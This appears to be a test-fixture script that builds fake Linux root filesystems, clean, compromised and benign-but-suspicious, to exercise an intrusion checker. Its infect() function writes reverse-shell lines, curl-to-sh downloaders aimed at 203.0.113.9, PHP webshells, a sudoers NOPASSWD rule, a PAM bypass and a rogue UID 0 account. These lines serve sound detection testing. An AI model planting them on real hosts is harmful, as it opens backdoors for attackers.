#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""mkroot.py — 為入侵檢查的測試佈置「假根目錄」：不碰真實系統，不使用任何真的惡意程式。

用法：mkroot.py 資料夾 clean|infect|benign|logs
  clean   一個乾淨的 Debian 風格系統（套件記錄與檔案一致、幾個正常行程、正常設定）
  infect  在 clean 之上，模擬一台被入侵的系統（改過的 /usr/bin 檔案、/tmp 裡的可疑程式與行程、ld.so.preload、可疑的 cron／systemd／
          .bashrc、新增的 UID 0 帳號與金鑰、反向 shell 特徵、不在清單的核心模組、隱藏行程、webshell 特徵字串…）；
          全部是無害的文字檔與符號連結：行程只是 /proc 裡的假資料夾，「挖礦」只是檔名叫 xmrig，「反向 shell」只是 fd 指向 socket 的紀錄
  benign  乾淨系統 + 一堆「看起來可疑但其實正常」的東西（NVIDIA 驅動的 tainted、更新後需要重新啟動的服務、AppImage 在 /tmp、
          自己的 cron、k3s／Docker 的行程與單元、pip 安裝的程式）：用來統計誤報
  logs    只建立日誌檔（auth.log／secure／journal JSON／wtmp／btmp 樣本）
"""
import hashlib, os, struct, sys, time, shutil

root = os.path.abspath(sys.argv[1])
mode = sys.argv[2]
NOW = int(time.time())


def w(path, data="", mode=None, mtime=None, binary=False):
    p = root + path
    os.makedirs(os.path.dirname(p), exist_ok=True)
    if os.path.lexists(p):
        os.unlink(p)
    with open(p, "wb" if binary else "w") as f:
        f.write(data)
    if mode is not None:
        os.chmod(p, mode)
    if mtime is not None:
        os.utime(p, (mtime, mtime))
    return p


def ln(target, path):
    p = root + path
    os.makedirs(os.path.dirname(p), exist_ok=True)
    if os.path.lexists(p):
        os.unlink(p)
    os.symlink(target, p)


def md5(b):
    return hashlib.md5(b).hexdigest()


ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 9 + b"fake-binary-"
OLD = NOW - 90 * 86400


def pkg_file(pkg, path, content, mode=0o755):
    """套件裝的檔案：寫檔、記進 .list 與 .md5sums"""
    w(path, content, mode, mtime=OLD, binary=isinstance(content, bytes))
    lst = root + "/var/lib/dpkg/info/%s.list" % pkg
    os.makedirs(os.path.dirname(lst), exist_ok=True)
    with open(lst, "a") as f:
        f.write(path + "\n")
    data = content if isinstance(content, bytes) else content.encode()
    with open(root + "/var/lib/dpkg/info/%s.md5sums" % pkg, "a") as f:
        f.write("%s  %s\n" % (md5(data), path[1:]))


def proc(pid, comm, ppid=1, exe=None, cmdline=None, uid=1000, fds=None, environ=None, nostat=False, start_age=3600, utime=10, ns="mnt:[4026531841]", cgroup="0::/user.slice/user-1000.slice\n"):
    d = "/proc/%d" % pid
    w(d + "/comm", comm + "\n")
    w(d + "/status", "Name:\t%s\nTgid:\t%d\nPid:\t%d\nPPid:\t%d\nUid:\t%d\t%d\t%d\t%d\n" % (comm, pid, pid, ppid, uid, uid, uid, uid))
    if not nostat:
        # 欄位 22 starttime 以 ticks（100 Hz）計，uptime 是 /proc/uptime 的第一欄
        start = int((100000 - start_age) * 100)
        fields = ["S", str(ppid), "1", "1", "0", "-1", "4194560", "0", "0", "0", "0", str(utime * 100), "0", "0", "0", "20", "0", "1", "0", str(start), "1000000", "100"]
        w(d + "/stat", "%d (%s) %s\n" % (pid, comm, " ".join(fields)))
    if cmdline is not None:
        w(d + "/cmdline", cmdline.replace(" ", "\0") + "\0")
    else:
        w(d + "/cmdline", "")
    if exe:
        ln(exe, d + "/exe")
    if fds:
        for n, tgt in fds.items():
            ln(tgt, d + "/fd/%d" % n)
    else:
        os.makedirs(root + d + "/fd", exist_ok=True)
    if environ:
        w(d + "/environ", "\0".join(environ) + "\0")
    ln(ns, d + "/ns/mnt")
    w(d + "/cgroup", cgroup)
    w(d + "/maps", "")


def tcp_line(i, lip, lport, rip, rport, st, inode, uid=1000):
    def hx(ip):
        return "".join("%02X" % int(x) for x in reversed(ip.split(".")))
    return "%4d: %s:%04X %s:%04X %02X 00000000:00000000 00:00000000 00000000 %5d        0 %d 1 0\n" % (i, hx(lip), lport, hx(rip), rport, st, uid, inode)


def base():
    if os.path.exists(root):
        shutil.rmtree(root)
    os.makedirs(root)
    w("/etc/os-release", 'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\nID=debian\n')
    w("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nsshd:x:105:65534::/run/sshd:/usr/sbin/nologin\npake:x:1000:1000:Pake:/home/pake:/bin/bash\n")
    w("/etc/group", "root:x:0:\nsudo:x:27:pake\nwww-data:x:33:\npake:x:1000:\n")
    w("/etc/hosts", "127.0.0.1 localhost\n", mtime=OLD)
    w("/etc/passwd", open(root + "/etc/passwd").read(), mtime=OLD)
    w("/etc/group", open(root + "/etc/group").read(), mtime=OLD)
    w("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin prohibit-password\nPasswordAuthentication no\nUsePAM yes\nSubsystem sftp /usr/lib/openssh/sftp-server\n", mtime=OLD)
    w("/etc/pam.d/common-auth", "auth\t[success=1 default=ignore]\tpam_unix.so nullok\nauth\trequisite\t\t\tpam_deny.so\nauth\trequired\t\t\tpam_permit.so\n", mtime=OLD)
    w("/etc/pam.d/sshd", "@include common-auth\naccount required pam_nologin.so\nsession required pam_limits.so\n", mtime=OLD)
    w("/etc/sudoers", "Defaults\tenv_reset\nroot\tALL=(ALL:ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL\n", 0o644, mtime=OLD)
    w("/etc/crontab", "SHELL=/bin/sh\n17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n", mtime=OLD)
    w("/etc/cron.d/e2scrub_all", "30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/e2fsprogs/e2scrub_all_cron\n", mtime=OLD)
    pkg_file("cron", "/etc/cron.d/e2scrub_all", open(root + "/etc/cron.d/e2scrub_all").read(), 0o644)
    # 套件裝的執行檔與函式庫
    for n in ("ls", "ps", "ss", "sudo", "su", "passwd", "bash", "cat", "find", "top", "netstat", "login", "foo"):
        pkg_file("coreutils" if n in ("ls", "cat") else n, "/usr/bin/" + n, ELF + n.encode())
    pkg_file("openssh-server", "/usr/sbin/sshd", ELF + b"sshd")
    pkg_file("libpam-modules", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so", ELF + b"pam_unix")
    pkg_file("libpam-modules", "/usr/lib/x86_64-linux-gnu/security/pam_permit.so", ELF + b"pam_permit")
    pkg_file("libc6", "/usr/lib/x86_64-linux-gnu/libc.so.6", ELF + b"libc")
    pkg_file("systemd", "/usr/lib/systemd/system/ssh.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n", 0o644)
    pkg_file("cron", "/usr/lib/systemd/system/cron.service", "[Service]\nExecStart=/usr/sbin/cron -f\n", 0o644)
    pkg_file("systemd", "/usr/lib/systemd/system/systemd-journald.service", "[Service]\nExecStart=/usr/lib/systemd/systemd-journald\n", 0o644)
    ln("usr/bin", "/bin")
    ln("usr/sbin", "/sbin")
    w("/var/lib/dpkg/diversions", "")
    w("/var/lib/dpkg/status", "")
    # 使用者
    w("/home/pake/.bashrc", "# ~/.bashrc\nalias ll='ls -l'\nexport PATH=$PATH:~/bin\n", mtime=OLD)
    w("/home/pake/.profile", "# ~/.profile\n", mtime=OLD)
    w("/home/pake/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKeyForTestingOnlyFakeKeyForTestingOnly pake@laptop\n", 0o600, mtime=OLD)
    w("/root/.bashrc", "# root bashrc\n", mtime=OLD)
    # 行程
    w("/proc/uptime", "100000.00 90000.00\n")
    w("/proc/sys/kernel/pid_max", "4194304\n")
    w("/proc/sys/kernel/ns_last_pid", "2000\n")
    w("/proc/sys/kernel/osrelease", "6.8.0-test\n")
    w("/proc/sys/kernel/tainted", "0\n")
    w("/proc/sys/kernel/kptr_restrict", "1\n")
    w("/proc/sys/kernel/dmesg_restrict", "1\n")
    proc(1, "systemd", 0, "/usr/lib/systemd/systemd", "/sbin/init", 0)
    proc(500, "sshd", 1, "/usr/sbin/sshd", "/usr/sbin/sshd -D", 0, fds={0: "/dev/null", 1: "socket:[9001]", 2: "socket:[9001]"})
    proc(900, "bash", 899, "/usr/bin/bash", "-bash", 1000, fds={0: "/dev/pts/0", 1: "/dev/pts/0", 2: "/dev/pts/0"})
    proc(901, "cron", 1, "/usr/sbin/cron", "/usr/sbin/cron -f", 0)
    w("/proc/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" + tcp_line(0, "0.0.0.0", 22, "0.0.0.0", 0, 10, 9100, 0))
    w("/proc/net/tcp6", "  sl  local_address rem_address   st\n")
    w("/proc/net/udp", "  sl  local_address rem_address   st\n")
    w("/proc/net/udp6", "  sl  local_address rem_address   st\n")
    # 核心
    w("/proc/modules", "ext4 1048576 1 - Live 0x0\nnf_tables 262144 0 - Live 0x0\n")
    w("/lib/modules/6.8.0-test/modules.dep", "kernel/fs/ext4/ext4.ko.zst: kernel/fs/jbd2/jbd2.ko.zst\nkernel/net/netfilter/nf_tables.ko.zst:\n")
    os.makedirs(root + "/sys/module/ext4", exist_ok=True)
    w("/sys/module/ext4/initstate", "live\n")
    w("/sys/module/nf_tables/initstate", "live\n")
    os.makedirs(root + "/sys/fs/cgroup/system.slice/ssh.service", exist_ok=True)
    w("/sys/fs/cgroup/system.slice/ssh.service/cgroup.procs", "500\n")
    w("/sys/fs/cgroup/cgroup.procs", "1\n")
    os.makedirs(root + "/tmp", exist_ok=True)
    os.makedirs(root + "/var/tmp", exist_ok=True)
    os.makedirs(root + "/dev/shm", exist_ok=True)
    os.makedirs(root + "/var/www/html", exist_ok=True)
    w("/var/www/html/index.php", "<?php echo 'hello'; ?>\n")


def infect():
    # --- 完整性 ---
    w("/usr/bin/ps", ELF + b"TROJANED-ps", 0o755, mtime=NOW - 3600, binary=True)      # 關鍵檔案內容被換（md5 不符）
    w("/usr/bin/foo", ELF + b"modified-foo", 0o755, mtime=NOW - 7200, binary=True)    # 一般程式被換
    w("/usr/bin/kworkerd", ELF + b"dropper", 0o755, mtime=NOW - 600, binary=True)     # 不屬於任何套件的執行檔
    # --- 檔案系統 ---
    os.makedirs(root + "/tmp/.x", exist_ok=True)
    w("/tmp/.x/xmrig", ELF + b"fake-miner", 0o755, binary=True)                      # 假挖礦程式（只是檔名；其實是文字）
    w("/tmp/.x/libhide.so", ELF + b"fake-preload", 0o755, binary=True)
    w("/tmp/.x/run", "#!/bin/sh\necho harmless\n", 0o755)
    w("/tmp/.x/rootsh", ELF + b"suid-shell-copy", 0o4755, binary=True)               # setuid 的 shell 複本
    os.makedirs(root + "/tmp/. ", exist_ok=True)                                      # 「. 」混淆名稱
    os.makedirs(root + "/dev/shm/.hidden", exist_ok=True)
    w("/dev/evil", "regular file in /dev\n", 0o755)
    w("/usr/lib/.hidden_tools/payload", "x")                                          # 系統目錄裡的隱藏資料夾
    w("/usr/bin/newsuid", ELF + b"suid", 0o4755, mtime=NOW - 60, binary=True)           # 新增的 setuid 檔（也不屬於套件）
    w("/etc/rc.local", "#!/bin/sh\nnc -e /bin/sh 203.0.113.9 4444 &\nexit 0\n", 0o755, mtime=NOW - 60)
    w("/etc/profile.d/zz-update.sh", "curl -s http://203.0.113.9/q | sh\n", 0o644, mtime=NOW - 60)
    w("/etc/environment", "PATH=/usr/bin\nLD_PRELOAD=/tmp/.x/libhide2.so\n", mtime=NOW - 60)
    w("/etc/ld.so.conf.d/evil.conf", "/tmp/.x/lib\n")
    w("/usr/lib/systemd/system/zz-extra.service", "[Service]\nExecStart=/usr/bin/cat\n", 0o644, mtime=OLD)   # 套件目錄裡不屬於套件的單元
    os.unlink(root + "/usr/bin/netstat")                                                # 套件檔案不見了
    w("/usr/bin/badperm", "#!/bin/sh\n", 0o777)                                       # 任何人可寫
    w("/etc/hosts", "127.0.0.1 localhost\n203.0.113.5 update.example.test\n", mtime=NOW - 600)   # 最近被改
    w("/var/www/html/uploads/shell.php", "<?php eval(base64_decode($_POST['c'])); ?>\n")
    w("/var/www/html/uploads/image.php", "<?php echo 1; ?>\n")
    w("/var/www/html/lib.php", "<?php system($_GET['cmd']); ?>\n")
    # --- 持久化 ---
    w("/etc/cron.d/backdoor", "* * * * * root curl http://203.0.113.9/x.sh | sh\n", 0o644, mtime=NOW - 300)
    w("/var/spool/cron/crontabs/pake", "@reboot /tmp/.x/run\n*/5 * * * * /var/tmp/.k/job.sh\n", 0o600, mtime=NOW - 300)
    w("/etc/systemd/system/systemd-update.service", "[Unit]\nDescription=update\n[Service]\nExecStart=/tmp/.x/xmrig --donate-level 1\nRestart=always\n", 0o644, mtime=NOW - 300)
    w("/home/pake/.bashrc", open(root + "/home/pake/.bashrc").read() + "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1 &\ncurl -s http://203.0.113.9/p | sh\n", mtime=NOW - 200)
    w("/etc/ld.so.preload", "/tmp/.x/libhide.so\n", 0o644, mtime=NOW - 100)
    w("/etc/pam.d/common-auth", "auth\tsufficient\tpam_permit.so\n" + open(root + "/etc/pam.d/common-auth").read(), mtime=NOW - 100)
    w("/usr/lib/x86_64-linux-gnu/security/pam_evil.so", ELF + b"evil", 0o755, binary=True)   # 不屬於套件的 PAM 模組
    w("/etc/sudoers", open(root + "/etc/sudoers").read() + "ALL ALL=(ALL) NOPASSWD: ALL\n", 0o644, mtime=NOW - 100)
    w("/home/pake/.ssh/authorized_keys", open(root + "/home/pake/.ssh/authorized_keys").read() + 'command="/tmp/.x/run",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEvilEvilEvilEvilEvilEvilEvilEvilEvilEvilEvil evil@x\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINewNewNewNewNewNewNewNewNewNewNewNewNewNew new@host\n', 0o600, mtime=NOW - 100)
    w("/root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIRootRootRootRootRootRootRootRootRootRoot root@evil\n", 0o600, mtime=NOW - 100)
    # 帳號
    w("/etc/passwd", open(root + "/etc/passwd").read() + "toor:x:0:0:toor:/root:/bin/bash\nbackup2:x:998:998::/var/lib/backup2:/bin/bash\neve:x:1001:1001::/home/eve:/bin/bash\nnopw::1002:1002::/home/nopw:/bin/sh\n", mtime=NOW - 300)
    w("/etc/group", open(root + "/etc/group").read().replace("sudo:x:27:pake", "sudo:x:27:pake,eve"), mtime=NOW - 300)
    w("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin yes\nAuthorizedKeysFile /var/tmp/.k/keys\nPermitEmptyPasswords yes\nMatch Address 203.0.113.0/24\n    PasswordAuthentication yes\n    PermitRootLogin yes\n", mtime=NOW - 100)
    w("/home/pake/.config/autostart/update.desktop", "[Desktop Entry]\nName=Update\nExec=sh -c 'curl http://203.0.113.9/a | sh'\nType=Application\n")
    w("/etc/modprobe.d/evil.conf", "install usb_storage /bin/sh -c 'curl http://203.0.113.9/m | sh'\n")
    # --- 行程 ---
    proc(101, "xmrig", 1, "/tmp/.x/xmrig", "/tmp/.x/xmrig --donate-level 1 -o stratum+tcp://pool.example.test:3333", 1000, fds={0: "/dev/null", 1: "/dev/null", 2: "/dev/null", 3: "socket:[5101]"}, start_age=40000, utime=39000)
    proc(102, "worker", 1, "/tmp/.y (deleted)", "/tmp/.y", 1000)
    proc(103, "app", 900, "/usr/bin/cat", "cat", 1000, environ=["HOME=/home/pake", "LD_PRELOAD=/tmp/.x/libhide.so"])
    w("/proc/103/maps", "7f0000000000-7f0000010000 r-xp 00000000 00:00 0 /tmp/.x/libhide.so\n")
    proc(110, "hogd", 1, "/home/pake/bin/hogd", "hogd", 1000, start_age=40000, utime=39000)    # 長時間吃滿處理器的未知行程
    proc(104, "sshd", 1, "/home/pake/sshd", "/usr/sbin/sshd -D", 1000)
    proc(105, "bash", 1, "/usr/bin/bash", "bash -i", 1000, fds={0: "socket:[5001]", 1: "socket:[5001]", 2: "socket:[5001]"})
    proc(106, "ghost", 1, "/usr/bin/cat", "cat", 1000, nostat=True)                    # 隱藏行程：/proc 列舉看不到（沒有 stat），但直接查得到
    w("/sys/fs/cgroup/system.slice/evil.service/cgroup.procs", "777\n")                 # cgroup 有、/proc 完全沒有
    proc(107, "nginx", 1, "/usr/bin/foo (deleted)", "nginx: master", 33)               # 更新後需要重新啟動（原檔被新版取代）
    proc(108, "c2agent", 1, "/tmp/.x/c2", "/tmp/.x/c2", 1000, fds={0: "/dev/null", 1: "/dev/null", 2: "/dev/null", 3: "socket:[5108]", 4: "socket:[5109]"})
    w("/tmp/.x/c2", ELF + b"c2", 0o755, binary=True)
    tcp = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
    tcp += tcp_line(0, "0.0.0.0", 22, "0.0.0.0", 0, 10, 9100, 0)
    tcp += tcp_line(1, "10.0.0.5", 41000, "203.0.113.9", 4444, 1, 5001)
    tcp += tcp_line(2, "10.0.0.5", 41001, "198.51.100.7", 3333, 1, 5101)
    tcp += tcp_line(3, "10.0.0.5", 41002, "198.51.100.8", 443, 1, 5108)
    tcp += tcp_line(4, "0.0.0.0", 31337, "0.0.0.0", 0, 10, 5109)
    tcp += tcp_line(5, "10.0.0.5", 41003, "192.0.2.50", 9001, 1, 5110)
    w("/proc/net/tcp", tcp)
    proc(109, "torclient", 1, "/usr/bin/cat", "cat", 1000, fds={3: "socket:[5110]"})
    # --- 核心 ---
    w("/proc/modules", "ext4 1048576 1 - Live 0x0\nnf_tables 262144 0 - Live 0x0\nevilmod 16384 0 - Live 0x0 (OE)\n")
    os.makedirs(root + "/sys/module/hiddenmod", exist_ok=True)
    w("/sys/module/hiddenmod/initstate", "live\n")
    w("/proc/sys/kernel/tainted", "12288\n")


def benign():
    # 看起來可疑但其實正常：NVIDIA、重啟、AppImage、使用者 cron、k3s、pip
    w("/proc/modules", "ext4 1048576 1 - Live 0x0\nnf_tables 262144 0 - Live 0x0\nnvidia 56000000 40 nvidia_modeset, Live 0x0 (POE)\nnvidia_uvm 4000000 0 - Live 0x0 (POE)\nnvidia_drm 90000 6 - Live 0x0 (POE)\n")
    w("/lib/modules/6.8.0-test/modules.dep", "kernel/fs/ext4/ext4.ko.zst:\nkernel/net/netfilter/nf_tables.ko.zst:\nupdates/dkms/nvidia.ko.zst:\nupdates/dkms/nvidia-uvm.ko.zst:\nupdates/dkms/nvidia-drm.ko.zst:\n")
    for m in ("nvidia", "nvidia_uvm", "nvidia_drm"):
        os.makedirs(root + "/sys/module/" + m, exist_ok=True)
        w("/sys/module/%s/initstate" % m, "live\n")
    w("/proc/sys/kernel/tainted", "12289\n")
    proc(201, "gnome-shell", 1, "/usr/bin/foo (deleted)", "gnome-shell", 1000)    # 更新後需要重新啟動
    os.makedirs(root + "/tmp/.mount_AppImgXYZ/usr/bin", exist_ok=True)
    w("/tmp/.mount_AppImgXYZ/usr/bin/app", ELF + b"app", 0o755, binary=True)
    proc(202, "app", 900, "/tmp/.mount_AppImgXYZ/usr/bin/app", "/tmp/.mount_AppImgXYZ/usr/bin/app", 1000)
    w("/var/spool/cron/crontabs/pake", "0 3 * * * /home/pake/bin/backup.sh\n", 0o600, mtime=NOW - 86400 * 30)
    w("/usr/local/bin/k3s", ELF + b"k3s", 0o755, binary=True)
    w("/etc/systemd/system/k3s.service", "[Unit]\nDescription=k3s\n[Service]\nExecStart=/usr/local/bin/k3s server\n", 0o644, mtime=OLD)
    proc(203, "k3s", 1, "/usr/local/bin/k3s", "/usr/local/bin/k3s server", 0, ns="mnt:[4026531841]")
    proc(204, "containerd-shim", 1, "/usr/bin/foo", "containerd-shim", 0, cgroup="0::/system.slice/docker-abcdef.scope\n")
    proc(205, "nginx", 204, "/usr/sbin/nginx", "nginx: worker", 33, ns="mnt:[4026532999]", cgroup="0::/system.slice/docker-abcdef.scope\n")
    w("/home/pake/.local/bin/httpie", "#!/usr/bin/python3\n", 0o755)
    proc(206, "python3", 900, "/usr/bin/foo", "python3 -m http.server 8000", 1000, fds={3: "socket:[5201]"})
    proc(207, "Web Content", 900, "/usr/bin/foo", "firefox -contentproc", 1000)
    w("/proc/net/tcp", "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" + tcp_line(0, "0.0.0.0", 22, "0.0.0.0", 0, 10, 9100, 0) + tcp_line(1, "0.0.0.0", 8000, "0.0.0.0", 0, 10, 5201))


def logs():
    # 日誌檔（Debian 與 Fedora 風格）
    base_t = NOW - 6 * 3600
    lines = []
    for i in range(30):
        t = time.localtime(base_t + i * 60)
        stamp = time.strftime("%Y-%m-%dT%H:%M:%S.123456+08:00", time.gmtime(base_t + i * 60 + 8 * 3600))
        lines.append("%s host sshd[%d]: Failed password for invalid user admin from 203.0.113.%d port 40%03d ssh2" % (stamp, 1000 + i, 9 + i % 2, i))
    w("/var/log/auth.log", "\n".join(lines) + "\n")


mkdict = {"clean": lambda: base(), "infect": lambda: infect(), "benign": lambda: (base(), benign()), "logs": lambda: (os.makedirs(root, exist_ok=True), logs())}
if mode == "infect":
    # infect 是疊在 clean 之上
    if not os.path.exists(root + "/etc/passwd"):
        base()
    infect()
else:
    mkdict[mode]()
